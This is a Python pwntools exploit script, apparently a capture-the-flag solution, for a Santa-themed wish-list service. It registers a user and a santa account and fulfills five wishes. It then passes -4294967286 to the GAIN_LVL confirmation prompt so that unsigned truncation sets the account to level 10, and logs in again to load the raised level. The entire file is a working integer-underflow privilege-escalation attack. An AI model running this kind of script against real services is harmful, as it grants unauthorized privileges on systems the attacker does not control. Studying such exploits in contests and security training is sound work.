#!/usr/bin/env python3
"""GAIN_LVL underflow: wrap a negative confirmation to level 10 in the DB."""

import os
import re
import sys

from pwn import context, remote

context.log_level = "error"

host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
port = int(sys.argv[2]) if len(sys.argv) > 2 else 1337

io = remote(host, port)
io.recvuntil(b"\n> ")


def cmd(data):
    io.sendline(data.encode() if isinstance(data, str) else data)
    return io.recvuntil(b"\n> ")[:-3]


suffix = os.urandom(4).hex()
helper = "h" + suffix
santa = "s" + suffix

# Create five importance-1 wishes for the santa to fulfill.
cmd(f"REGISTER {helper} p user")
cmd(f"LOGIN {helper} p")
for i in range(5):
    cmd(f"WISH 1 helper-wish-{suffix}-{i}")
cmd("COMMIT")
wish_ids = re.findall(rb"^(\d+)\. ", cmd("LIST"), re.M)
cmd("LOGOUT")

# Register level-1 santa and fulfill the five wishes.
cmd(f"REGISTER {santa} p santa")
cmd(f"LOGIN {santa} p")
for wish_id in wish_ids:
    cmd(b"FULFILL " + wish_id)

# 10 - 2**32 = -4294967286; truncated to unsigned int it becomes 10.
io.sendline(b"GAIN_LVL")
io.recvuntil(b"Confirm your new level (enter 2): ")
io.sendline(b"-4294967286")
io.recvuntil(b"\n> ")

# DB is level 10 already; relogin loads it into the session.
cmd("LOGOUT")
print(cmd(f"LOGIN {santa} p").decode(errors="replace"))
print(cmd("LIST").decode(errors="replace"))
io.close()
